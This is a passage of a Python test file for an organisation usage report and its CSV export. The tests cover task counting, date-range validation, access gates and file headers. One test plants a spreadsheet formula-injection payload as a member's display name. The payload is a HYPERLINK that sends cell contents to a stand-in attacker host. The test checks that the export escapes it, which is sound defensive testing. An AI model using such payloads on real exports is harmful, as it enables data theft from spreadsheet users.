    assert set(body) == {"window", "rows", "company", "rest", "ai"}
    for row in body["rows"]:
        assert set(row) == {"email", "name", "status", "days_active", "questions",
                            "credits", "apps", "last_active"}


# ── (n) task 6270: a run or a sandbox call writes no task by hand ───────────


async def _post_task(ns: Any, user: Any, body: dict[str, Any]) -> httpx.Response:
    """``POST /projects/tasks`` of the real router, as *user*."""
    from acb_auth import get_current_user
    from acb_common.db import bind_tenant, clear_tenant, release_tenant
    from fastapi import FastAPI
    from gateway.routes.projects import router

    async def _caller() -> Any:
        bind_tenant(user.organization_id)
        return user

    app = FastAPI()
    app.include_router(router)
    app.dependency_overrides[get_current_user] = _caller
    async with tenant_engine_scope(ns.dsn):
        scope = clear_tenant()
        try:
            async with httpx.AsyncClient(transport=httpx.ASGITransport(app=app),
                                         base_url="http://gateway.test") as client:
                return await client.post("/projects/tasks", json=body)
        finally:
            release_tenant(scope)


async def test_n_a_task_of_a_dispatched_run_or_a_sandbox_call_is_not_counted(ns) -> None:
    """Task 6270. ``check_task_values`` stamps ``agent`` on the task of a
    dispatched run and of a sandbox call. The report then gives the member
    no day, no app and no last active for it. A task that the member makes
    by hand counts. The member and the rows of this test go at its end, so
    the counts of the tests above do not move."""
    import dataclasses

    from acb_auth import SandboxScope, UserContext, UserRole

    runner = _email("runner")
    with ns.p.admin_engine.begin() as c:
        _seed_person(c, ns.a, runner, "owner", "active")
        space, lane = _project(c, ns.a, runner)
        # A root is a space, and a space holds no task. So the tasks go in a
        # project under it, which uses the lanes of the space.
        proj = (str(uuid.uuid4()), lane)
        c.execute(text(
            "INSERT INTO pm_projects (id, organization_id, name, created_by, "
            "parent_project_id) VALUES (:id, CAST(:o AS uuid), 'usage run', :e, :s)"),
            {"id": proj[0], "o": ns.a, "e": runner, "s": space})
        # The task of the run. `import` is no act by hand, so it adds nothing.
        run_task = str(uuid.uuid4())
        c.execute(text(
            "INSERT INTO pm_tasks (id, organization_id, project_id, root_project_id, "
            "task_number, status_id, title, created_by, created_at, source) VALUES "
            "(:id, CAST(:o AS uuid), :p, :r, 990001, :s, 'never shown', :e, :at, "
            "'import')"),
            {"id": run_task, "o": ns.a, "p": proj[0], "r": space, "s": lane,
             "e": runner, "at": _ist(10, 12)})
    try:
        access = await _resolve(ns, runner, ns.a)
        member = UserContext(email=runner, role=UserRole.EMPLOYEE, access=access,
                             organization_id=ns.a)
        run = dataclasses.replace(member, run_agent="projects-assistant", run_task=run_task)
        sandbox = dataclasses.replace(member, sandbox=SandboxScope(
            run_id="run-6270", thread_id="thread-6270", phase="run"))

        def row(body: dict[str, Any]) -> dict[str, Any]:
            return _rows(body)[runner]

        idle = {"days_active": 0, "apps": [], "last_active": None}
        before = row((await _get(ns, _email("admin"))).json())
        assert {k: before[k] for k in idle} == idle

        made: list[str] = []
        for who in (run, sandbox):
            r = await _post_task(ns, who, {"project_id": proj[0], "title": "by a machine"})
            assert r.status_code == 201, r.text
            made.append(str(r.json()["id"]))
        with ns.p.admin_engine.begin() as c:
            sources = [c.execute(text(
                "SELECT source FROM pm_tasks WHERE id = CAST(:t AS uuid)"),
                {"t": t}).scalar() for t in made]
        assert sources == ["agent", "agent"]
        after = row((await _get(ns, _email("admin"))).json())
        assert {k: after[k] for k in idle} == idle

        r = await _post_task(ns, member, {"project_id": proj[0], "title": "by hand"})
        assert r.status_code == 201, r.text
        with ns.p.admin_engine.begin() as c:
            assert c.execute(text(
                "SELECT source FROM pm_tasks WHERE id = CAST(:t AS uuid)"),
                {"t": str(r.json()["id"])}).scalar() == "manual"
        mine = row((await _get(ns, _email("admin"))).json())
        assert mine["days_active"] == 1
        assert "projects" in mine["apps"]
        assert mine["last_active"] == datetime.now(IST).date().isoformat()
    finally:
        with ns.p.admin_engine.begin() as c:
            for table in ("pm_activities", "pm_task_assignees", "pm_task_watchers"):
                c.execute(text(
                    f"DELETE FROM {table} WHERE task_id IN (SELECT id FROM pm_tasks "
                    "WHERE root_project_id = :r)"), {"r": space})
            c.execute(text("DELETE FROM pm_tasks WHERE root_project_id = :r"), {"r": space})
            c.execute(text("DELETE FROM pm_projects WHERE id = :p"), {"p": proj[0]})
            c.execute(text("DELETE FROM pm_task_statuses WHERE project_id = :r"),
                      {"r": space})
            c.execute(text("DELETE FROM pm_projects WHERE id = :r"), {"r": space})
            c.execute(text("DELETE FROM app_user WHERE email = :e"), {"e": runner})


# ── (o) task 6272: the mark of a copy survives a stop and a delete ──────────


async def _call(ns: Any, user: Any, method: str, path: str, body: Any = None) -> httpx.Response:
    """One request of the real Projects router, as *user*."""
    from acb_auth import get_current_user
    from acb_common.db import bind_tenant, clear_tenant, release_tenant
    from fastapi import FastAPI
    from gateway.routes.projects import router

    async def _caller() -> Any:
        bind_tenant(user.organization_id)
        return user

    app = FastAPI()
    app.include_router(router)
    app.dependency_overrides[get_current_user] = _caller
    async with tenant_engine_scope(ns.dsn):
        scope = clear_tenant()
        try:
            async with httpx.AsyncClient(transport=httpx.ASGITransport(app=app),
                                         base_url="http://gateway.test") as client:
                return await client.request(method, path, json=body)
        finally:
            release_tenant(scope)


@pytest.mark.parametrize("end", ["stop", "delete_first"])
async def test_o_a_stopped_or_first_deleted_series_adds_nothing(ns, end) -> None:
    """Task 6272. The real routes set a rule on a task of 60 days ago and close
    it today, so ``spawn_successor`` makes the copy. Then the series is stopped,
    or its first row is deleted. The copy of today adds no day, no app and no
    last active to the creator."""
    from acb_auth import UserContext, UserRole

    maker = _email(f"maker-{end.replace('_', '-')}")
    first, done = str(uuid.uuid4()), str(uuid.uuid4())
    with ns.p.admin_engine.begin() as c:
        _seed_person(c, ns.a, maker, "owner", "active")
        space, lane = _project(c, ns.a, maker)
        proj = str(uuid.uuid4())
        c.execute(text(
            "INSERT INTO pm_task_statuses (id, organization_id, project_id, name, category, "
            "position) VALUES (:id, CAST(:o AS uuid), :p, 'Done', 'done', 20)"),
            {"id": done, "o": ns.a, "p": space})
        c.execute(text(
            "INSERT INTO pm_projects (id, organization_id, name, created_by, "
            "parent_project_id) VALUES (:id, CAST(:o AS uuid), 'usage series', :e, :s)"),
            {"id": proj, "o": ns.a, "e": maker, "s": space})
        c.execute(text(
            "INSERT INTO pm_tasks (id, organization_id, project_id, root_project_id, "
            "task_number, status_id, title, created_by, created_at, source) VALUES "
            "(:id, CAST(:o AS uuid), :p, :r, 990101, :s, 'never shown', :e, :at, 'manual')"),
            {"id": first, "o": ns.a, "p": proj, "r": space, "s": lane, "e": maker,
             "at": _ist(60, 9)})
    try:
        access = await _resolve(ns, maker, ns.a)
        user = UserContext(email=maker, role=UserRole.EMPLOYEE, access=access,
                           organization_id=ns.a)
        r = await _call(ns, user, "PUT", f"/projects/tasks/{first}/recurrence",
                        {"freq": "daily"})
        assert r.status_code == 200, r.text
        r = await _call(ns, user, "PATCH", f"/projects/tasks/{first}", {"status_id": done})
        assert r.status_code == 200, r.text

        def series() -> list[Any]:
            with ns.p.admin_engine.connect() as c:
                return list(c.execute(text(
                    "SELECT id, recurrence_id, recurrence_copy, source, created_by FROM pm_tasks "
                    "WHERE root_project_id = CAST(:r AS uuid) ORDER BY created_at"), {"r": space}))

        rows = series()
        assert [(str(x.id) == first, x.recurrence_copy) for x in rows] == [
            (True, False), (False, True)]
        # The copy looks like a hand act of the creator in each other column.
        assert (rows[1].source, rows[1].created_by) == ("manual", maker)

        if end == "stop":
            r = await _call(ns, user, "DELETE", f"/projects/tasks/{first}/recurrence")
            assert r.status_code == 200 and r.json()["cleared"] is True, r.text
            assert [x.recurrence_id for x in series()] == [None, None]
            last = _ist(60, 9).date().isoformat()
        else:
            r = await _call(ns, user, "DELETE", f"/projects/tasks/{first}")
            assert r.status_code in (200, 204), r.text
            assert [str(x.id) for x in series()] == [str(rows[1].id)]
            last = None
        mine = _rows((await _get(ns, _email("admin"))).json())[maker]
        assert (mine["days_active"], mine["apps"], mine["last_active"]) == (0, [], last)
    finally:
        with ns.p.admin_engine.begin() as c:
            for table in ("pm_activities", "pm_task_assignees", "pm_task_watchers"):
                c.execute(text(
                    f"DELETE FROM {table} WHERE task_id IN (SELECT id FROM pm_tasks "
                    "WHERE root_project_id = :r)"), {"r": space})
            c.execute(text("DELETE FROM pm_tasks WHERE root_project_id = :r"), {"r": space})
            c.execute(text("DELETE FROM pm_recurrences WHERE project_id = :r"), {"r": space})
            c.execute(text("DELETE FROM pm_projects WHERE id = :p"), {"p": proj})
            c.execute(text("DELETE FROM pm_task_statuses WHERE project_id = :r"), {"r": space})
            c.execute(text("DELETE FROM pm_projects WHERE id = :r"), {"r": space})
            c.execute(text("DELETE FROM app_user WHERE email = :e"), {"e": maker})


# ── ORG-USAGE-2b: any range (§12.8, ORG-USAGE-2 items (a) and (b)) ──────────


def _range(start: date, end: date | None = None) -> str:
    query = f"start={start.isoformat()}"
    if end is not None:
        query += f"&end={end.isoformat()}"
    return f"{PATH}?{query}"


async def test_a_november_counts_its_30_days_only(ns) -> None:
    """Done-when (a). 23:30 in India on 30 November is inside. 00:10 in India
    on 1 December is outside, and so is 23:30 on 31 October."""
    ns.console.reply = (200, {"rows": [{"member": _email("member"), "credits": "2.5"}],
                              "windowDays": 30})
    r = await _get(ns, _email("admin"), path=_range(date(2025, 11, 1), date(2025, 11, 30)))
    assert r.status_code == 200, r.text
    body = r.json()
    assert body["window"] == {"start": "2025-11-01", "end": "2025-11-30", "days": 30,
                              "tz": "Asia/Kolkata"}
    member = _rows(body)[_email("member")]
    # 00:10 on 1 November, 15 November and 23:30 on 30 November.
    assert (member["questions"], member["days_active"]) == (3, 3)
    # The task at 23:30 on 30 November counts.
    assert member["apps"] == ["chat", "projects"]
    assert body["company"]["questions"] == 3
    assert body["company"]["used"] == 1
    # The Console read the same 30 India days, and its span matched.
    assert ns.console.calls[-1]["window"] == (date(2025, 11, 1), date(2025, 11, 30))
    assert body["ai"]["available"] is True
    assert member["credits"] == "2.5000"


async def test_a_the_outside_rows_fall_on_their_own_india_days(ns) -> None:
    """Positive control of (a): the rows outside November are in the data,
    each on its India day."""
    december = (await _get(ns, _email("admin"),
                           path=_range(date(2025, 12, 1), date(2025, 12, 1)))).json()
    member = _rows(december)[_email("member")]
    assert (member["questions"], member["days_active"]) == (1, 1)
    assert member["apps"] == ["chat", "projects"]
    assert december["window"]["days"] == 1
    october = (await _get(ns, _email("admin"),
                          path=_range(date(2025, 10, 31), date(2025, 10, 31)))).json()
    assert _rows(october)[_email("member")]["questions"] == 1


async def test_a_a_console_of_another_span_shows_no_credits(ns) -> None:
    """The credits check reads the real span. A Console that answers 7 days
    for a range of 30 is no answer, and the counts still show."""
    ns.console.reply = (200, {"rows": [], "windowDays": 7})
    body = (await _get(ns, _email("admin"),
                       path=_range(date(2025, 11, 1), date(2025, 11, 30)))).json()
    assert body["ai"]["available"] is False
    assert _rows(body)[_email("member")]["questions"] == 3


async def test_b_366_days_is_422_and_365_days_is_200(ns) -> None:
    """Done-when (b). 2024 is a leap year, so its 12 months are 366 days."""
    r = await _get(ns, _email("admin"), path=_range(date(2024, 1, 1), date(2024, 12, 31)))
    assert r.status_code == 422, r.text
    assert r.json()["detail"] == "a range is at most 365 days"
    assert ns.console.calls == []
    ns.console.reply = (200, {"rows": [], "windowDays": 365})
    r = await _get(ns, _email("admin"), path=_range(date(2025, 1, 1), date(2025, 12, 31)))
    assert r.status_code == 200, r.text
    assert r.json()["window"]["days"] == 365
    assert r.json()["ai"]["available"] is True


@pytest.mark.parametrize("query,reason", [
    ("start=2025-11-30&end=2025-11-01", "'end' is before 'start'"),
    # Fix round 1: these two were a 500 (an overflow, and a bound that
    # Postgres refuses).
    ("start=9999-12-31&end=9999-12-31", "'end' is more than 365 days after today"),
    ("start=0001-01-01&end=0001-01-02", "'start' is before 2000-01-01"),
    ("start=2025-11-01", "a range needs both 'start' and 'end'"),
    ("end=2025-11-30", "a range needs both 'start' and 'end'"),
])
async def test_b_an_unanswerable_range_is_422_before_any_read(ns, monkeypatch,
                                                             query, reason) -> None:
    from gateway.routes.admin import usage

    def _no_session() -> Any:
        raise AssertionError("a refused range opened a database session")

    monkeypatch.setattr(usage, "_tenant_session", _no_session)
    r = await _get(ns, _email("admin"), path=f"{PATH}?{query}")
    assert r.status_code == 422, r.text
    assert r.json()["detail"] == reason
    assert ns.console.calls == []


async def test_b_the_range_keeps_the_gates(ns) -> None:
    """A manager gets 403 for a range too, before any read."""
    r = await _get(ns, _email("manager"), path=_range(date(2025, 11, 1), date(2025, 11, 30)))
    assert r.status_code == 403, r.text
    assert ns.console.calls == []


# ── ORG-USAGE-2c: the CSV (§12.8, ORG-USAGE-2 item 2, done-when (c)) ────────

CSV_PATH = f"{PATH}.csv"

def _november_credits() -> tuple[int, dict[str, Any]]:
    """The Console answer of the CSV tests: credits for two members, credits
    of no member and of a stranger, over the 30 days of November."""
    return 200, {"windowDays": 30, "rows": [
        {"member": _email("member"), "calls": 3, "credits": "2.5000"},
        {"member": _email("admin"), "calls": 1, "credits": "1.2500"},
        {"member": "unattributed", "calls": 4, "credits": "1.0000"},
        {"member": "stranger@else.test", "calls": 1, "credits": "0.1250"},
    ]}


def _csv_lines(r: httpx.Response) -> list[list[str]]:
    import csv
    import io

    text_body = r.content.decode("utf-8")
    assert text_body.startswith("\ufeff"), "the file has no BOM"
    return list(csv.reader(io.StringIO(text_body[1:])))


def _november(path: str = CSV_PATH) -> str:
    return f"{path}?start=2025-11-01&end=2025-11-30"


async def test_csv_c_the_file_holds_the_rows_and_numbers_of_the_table(ns) -> None:
    """Done-when (c). The CSV of a range holds the rows and the numbers of the
    JSON of the same range, the headings of the tab, and no other column."""
    from gateway.routes.admin.usage import CSV_HEADINGS, CSV_REST_WORDS

    ns.console.reply = _november_credits()
    body = (await _get(ns, _email("admin"), path=_november(PATH))).json()
    r = await _get(ns, _email("admin"), path=_november())
    assert r.status_code == 200, r.text
    lines = _csv_lines(r)
    assert tuple(lines[0]) == CSV_HEADINGS
    assert all(len(line) == len(CSV_HEADINGS) for line in lines)

    members = lines[1:1 + len(body["rows"])]
    assert len(members) == len(body["rows"])
    by_name: dict[str, list[str]] = {}
    for line in members:
        by_name[line[0].removesuffix(" (invited)").removesuffix(" (suspended)")] = line
    for row in body["rows"]:
        line = by_name[row["name"] or row["email"]]
        assert line[1:] == [
            str(row["days_active"]), str(row["questions"]), row["credits"],
            str(len(row["apps"])), row["last_active"] or "Not in 90 days",
        ], row["email"]
        if row["status"] != "active":
            assert line[0].endswith(f" ({row['status']})")
    member = by_name[_email("member")]
    assert member[1:4] == ["3", "3", "2.5000"]  # the November numbers

    rest, company = lines[1 + len(body["rows"]):]
    assert rest == [CSV_REST_WORDS, "", "", body["rest"]["credits"], "", ""]
    c = body["company"]
    assert company[0].startswith(f"Company: {c['used']} of {c['members']} members used the app")
    assert company[1:] == ["", str(c["questions"]), c["credits"], "", ""]
    # The AI column adds up to the company total (§12.3).
    assert sum(Decimal(line[3]) for line in lines[1:-1]) == Decimal(c["credits"])
    # The rupee value shows only on the company line (D273 point 5).
    assert "₹" in company[0]
    assert not any("₹" in cell for line in lines[:-1] for cell in line)
    # No content of a message or a task (§12.5 rule 5).
    assert "never shown" not in r.content.decode("utf-8")


async def test_csv_the_headers_name_the_file_by_its_two_days(ns) -> None:
    ns.console.reply = _november_credits()
    r = await _get(ns, _email("admin"), path=_november())
    assert r.status_code == 200, r.text
    assert r.headers["content-type"] == "text/csv; charset=utf-8"
    assert r.headers["content-disposition"] == (
        'attachment; filename="usage-2025-11-01-to-2025-11-30.csv"')
    assert r.headers["cache-control"] == "no-store"
    assert r.headers["x-export-rows"] == str(len(_csv_lines(r)) - 3)
    # With no range, the file names the default 7 India days.
    today = datetime.now(IST).date()
    r = await _get(ns, _email("admin"), path=CSV_PATH)
    assert r.status_code == 200, r.text
    assert r.headers["content-disposition"] == (
        f'attachment; filename="usage-{(today - timedelta(days=6)).isoformat()}'
        f'-to-{today.isoformat()}.csv"')


async def test_csv_unavailable_credits_are_empty_cells(ns) -> None:
    """``ai.available`` false: each credit cell is empty, never 0, and the
    file has no rest line, as the tab has none."""
    from gateway.routes.admin.usage import CSV_REST_WORDS

    ns.console.wired = False
    r = await _get(ns, _email("admin"), path=_november())
    assert r.status_code == 200, r.text
    lines = _csv_lines(r)
    assert all(line[3] == "" for line in lines[1:])
    assert not any(line[0] == CSV_REST_WORDS for line in lines)
    member = next(line for line in lines if line[0] == _email("member"))
    assert member[1:3] == ["3", "3"]


async def test_csv_c_a_formula_name_is_guarded(ns) -> None:
    """A name is member text. A member named ``=HYPERLINK(...)`` exports with
    a leading ``'``, so a spreadsheet shows the text and runs nothing."""
    evil = '=HYPERLINK("https://evil.test/?d="&A1,"Click")'
    with ns.p.admin_engine.begin() as c:
        c.execute(text("UPDATE app_user SET display_name = :n WHERE email = :e"),
                  {"n": evil, "e": _email("idle")})
    try:
        r = await _get(ns, _email("admin"), path=_november())
        assert r.status_code == 200, r.text
        names = [line[0] for line in _csv_lines(r)[1:]]
        assert "'" + evil in names
        assert evil not in names
    finally:
        with ns.p.admin_engine.begin() as c:
            c.execute(text("UPDATE app_user SET display_name = email WHERE email = :e"),
                      {"e": _email("idle")})


@pytest.mark.parametrize("query", [
    "start=2024-01-01&end=2024-12-31",
    "start=2025-11-30&end=2025-11-01",
    "start=2025-11-01",
])
async def test_csv_b_a_bad_range_is_422_before_any_read(ns, monkeypatch, query) -> None:
    from gateway.routes.admin import usage

    def _no_session() -> Any:
        raise AssertionError("a refused range opened a database session")

    monkeypatch.setattr(usage, "_tenant_session", _no_session)
    r = await _get(ns, _email("admin"), path=f"{CSV_PATH}?{query}")
    assert r.status_code == 422, r.text
    assert "content-disposition" not in r.headers
    assert ns.console.calls == []


@pytest.mark.parametrize("key", ["manager", "member"])
async def test_csv_a_manager_and_a_member_get_403_and_no_console_call(ns, key) -> None:
    r = await _get(ns, _email(key), path=_november())
    assert r.status_code == 403, r.text
    assert "content-disposition" not in r.headers
    assert ns.console.calls == []


async def test_csv_an_org_off_the_flag_gets_404(ns, monkeypatch) -> None:
    from acb_common import get_settings

    monkeypatch.setattr(get_settings(), "member_usage_orgs", ns.b, raising=False)
    r = await _get(ns, _email("admin"), path=_november())
    assert r.status_code == 404, r.text
    assert ns.console.calls == []
